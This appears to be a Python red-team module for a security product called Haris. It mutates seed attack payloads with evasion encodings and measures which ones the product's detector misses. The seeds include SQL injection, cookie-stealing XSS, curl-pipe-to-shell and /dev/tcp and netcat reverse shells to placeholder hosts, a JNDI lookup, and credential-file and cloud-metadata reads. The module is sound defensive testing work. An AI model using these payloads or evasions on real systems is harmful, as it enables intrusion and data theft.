"""
حارس — الفريق الأحمر الآلي (الخبير العاشر).

يهاجم دفاعات حارس نفسها: يأخذ حمولات هجومية (بذور ثابتة + هجمات حقيقية صدّها النظام سابقاً)
ويولّد منها آلاف الأشكال المموّهة بأساليب التهرّب المعروفة (MITRE CAPEC)، ثم يقيس أيّها
تمرّ دون كشف. النتائج يستخدمها محرك التطور لسدّ الفجوات.
"""
from __future__ import annotations

import json
import random
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import quote

SEEDS = {
    "sqli": ["' OR '1'='1", "1' OR 1=1-- -", "' UNION SELECT username, password FROM users--", "1; DROP TABLE users",
             "' AND SLEEP(5)-- -", "admin'-- -", "1' AND extractvalue(1,concat(0x7e,version()))-- -",
             "') OR ('a'='a", "1 UNION ALL SELECT NULL,NULL,NULL--", "' OR 1=1 LIMIT 1-- -"],
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(document.cookie)>",
            "javascript:alert(1)", "<iframe src=javascript:alert(1)>", "<body onload=alert(1)>",
            "\"><script>fetch('//evil/'+document.cookie)</script>", "<a href=\"javascript:alert(1)\">x</a>",
            "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>"],
    "traversal": ["../../etc/passwd", "../../../../etc/shadow", "..\\..\\windows\\win.ini", "/proc/self/environ",
                  "php://filter/convert.base64-encode/resource=index.php", "file:///etc/passwd", "../.env"],
    "cmdi": ["; cat /etc/passwd", "| id", "&& whoami", "$(curl http://evil/x.sh | sh)", "`id`",
             "; bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "| nc 1.2.3.4 4444 -e /bin/sh"],
    "ssrf": ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/",
             "http://127.0.0.1:8080/admin", "gopher://127.0.0.1:6379/_FLUSHALL", "http://2130706433/"],
    "ssti": ["{{self.__class__.__mro__[1].__subclasses__()}}", "${jndi:ldap://evil.com/a}", "{{7*7}}",
             "${T(java.lang.Runtime).getRuntime().exec('id')}"],
}


# ---------------------------- أساليب التهرّب ----------------------------
def m_upper(s): return s.upper()
def m_altcase(s): return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))
def m_url(s): return quote(s, safe="")
def m_double_url(s): return quote(quote(s, safe=""), safe="")
def m_html_dec(s): return "".join(f"&#{ord(c)};" if not c.isalnum() else c for c in s)
def m_html_hex(s): return "".join(f"&#x{ord(c):x};" if not c.isalnum() else c for c in s)
def m_fullwidth(s): return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" and c.isalpha() else c for c in s)
def m_sql_comment_ws(s): return s.replace(" ", "/**/")
def m_tab_ws(s): return s.replace(" ", "\t")
def m_newline_ws(s): return s.replace(" ", "\n")
def m_plus_ws(s): return s.replace(" ", "+")
def m_js_escape(s): return "".join(f"\\u{ord(c):04x}" if c.isalpha() else c for c in s)
def m_zero_width(s): return "​".join(s[i:i + 3] for i in range(0, len(s), 3))
def m_shell_quotes(s):
    for cmd in ("cat", "whoami", "id", "bash", "curl", "nc", "sh"):
        s = s.replace(cmd, cmd[0] + "''" + cmd[1:] if len(cmd) > 1 else cmd)
    return s
def m_backslash(s):
    for cmd in ("cat", "whoami", "bash", "curl", "passwd", "etc"):
        s = s.replace(cmd, cmd[0] + "\\" + cmd[1:])
    return s
def m_ifs(s): return s.replace(" ", "${IFS}")
def m_path_dots(s): return s.replace("../", "....//")
def m_path_encoded(s): return s.replace("../", "..%2f").replace("/", "%2f")
def m_sql_char(s):
    import re
    return re.sub(r"'([^']{2,})'", lambda m: "CHAR(" + ",".join(str(ord(c)) for c in m.group(1)) + ")", s)


MUTATORS = {
    "identity": lambda s: s, "upper": m_upper, "altcase": m_altcase, "url": m_url, "double_url": m_double_url,
    "html_dec": m_html_dec, "html_hex": m_html_hex, "fullwidth": m_fullwidth, "sql_comment_ws": m_sql_comment_ws,
    "tab_ws": m_tab_ws, "newline_ws": m_newline_ws, "plus_ws": m_plus_ws, "js_escape": m_js_escape,
    "zero_width": m_zero_width, "shell_quotes": m_shell_quotes, "backslash": m_backslash, "ifs": m_ifs,
    "path_dots": m_path_dots, "path_encoded": m_path_encoded, "sql_char": m_sql_char,
}
# تركيبات من أسلوبين (مثل: تعليقات SQL + ترميز URL مزدوج)
COMBOS = [("sql_comment_ws", "double_url"), ("altcase", "url"), ("fullwidth", "url"), ("html_hex", "url"),
          ("tab_ws", "altcase"), ("js_escape", "url"), ("zero_width", "url"), ("shell_quotes", "ifs"),
          ("backslash", "url"), ("sql_char", "sql_comment_ws"), ("path_dots", "url")]


@dataclass
class Bypass:
    category: str
    seed: str
    mutator: str
    payload: str
    score: int


def load_corpus(data_dir: str | Path | None, limit: int = 300) -> dict[str, list[str]]:
    """الهجمات الحقيقية التي صدّها النظام تُضاف إلى بذور التدريب."""
    seeds = {k: list(v) for k, v in SEEDS.items()}
    if data_dir:
        f = Path(data_dir) / "attack_corpus.jsonl"
        if f.exists():
            seen = set()
            for line in reversed(f.read_text("utf-8").splitlines()):
                try:
                    e = json.loads(line)
                except ValueError:
                    continue
                p, c = e.get("payload", ""), e.get("category", "")
                if p and c in seeds and p not in seen and len(seen) < limit:
                    seen.add(p)
                    seeds[c].append(p)
    return seeds


def generate(seeds: dict[str, list[str]]):
    for cat, payloads in seeds.items():
        for seed in payloads:
            for name, fn in MUTATORS.items():
                yield cat, seed, name, fn(seed)
            for a, b in COMBOS:
                yield cat, seed, f"{a}+{b}", MUTATORS[b](MUTATORS[a](seed))


def run(score_fn, threshold: int = 5, data_dir=None, sample: int | None = None, seed: int = 7) -> dict:
    """يشغّل الهجوم ويرجع تقريراً بالمعدلات والحمولات التي تجاوزت الدفاع."""
    cases = list(generate(load_corpus(data_dir)))
    if sample and len(cases) > sample:
        cases = random.Random(seed).sample(cases, sample)
    bypasses, per_cat, per_mut = [], {}, {}
    seen = set()
    for cat, s, mut, payload in cases:
        if payload in seen:
            continue
        seen.add(payload)
        sc = score_fn(payload)
        ok = sc >= threshold
        pc = per_cat.setdefault(cat, [0, 0])
        pm = per_mut.setdefault(mut, [0, 0])
        pc[0] += 1; pm[0] += 1
        if not ok:
            pc[1] += 1; pm[1] += 1
            bypasses.append(Bypass(cat, s, mut, payload, sc))
    total = sum(v[0] for v in per_cat.values())
    return {"total": total, "bypassed": len(bypasses),
            "detection_rate": round(100 * (1 - len(bypasses) / max(total, 1)), 2),
            "per_category": per_cat, "per_mutator": per_mut, "bypasses": bypasses}
